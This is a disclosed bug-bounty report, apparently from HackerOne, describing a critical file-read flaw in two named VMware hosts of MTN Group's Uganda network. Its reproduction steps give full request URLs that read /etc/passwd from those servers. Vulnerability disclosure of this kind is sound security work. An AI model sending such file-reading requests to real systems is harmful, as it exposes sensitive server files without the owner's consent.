---
title: "2x Remote file inclusion within your VMware Instances"
type: raw-vuln-report
source: hackerone
program: mtn_group
platform_id: "1069105"
url: https://hackerone.com/reports/1069105
severity: critical
state: closed
published: 2021-08-19
submitted: 2020-12-31
fetched_at: 2026-11-04
immutable: true
---

# 2x Remote file inclusion within your VMware Instances

## Report Details
- **Report ID**: 1069105
- **URL**: https://hackerone.com/reports/1069105
- **State**: Closed
- **Severity**: critical
- **Submitted**: 2020-12-31T05:35:34.107Z
- **Disclosed**: 2021-08-19T20:16:25.820Z

## Reporter
- **Username**: 0x0luke
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: mtn_group

## Vulnerability Information
## Summary:
2x Remote file inclusion within your VMware Instances

##Hosts: 

nmc.vc.mtn.co.ug
h28a.n1.ips.mtn.co.ug

## Steps To Reproduce:
Navigate to the URLs given below, /etc/passwd will be displayed.

https://nmc.vc.mtn.co.ug/eam/vib?id=/etc/passwd
https://h28a.n1.ips.mtn.co.ug/eam/vib?id=/etc/passwd

## Impact

An attacker is able to view sensitive files on the server hosting this content and could potentially elevate this to a remote code execution.

## Attachments
No attachments
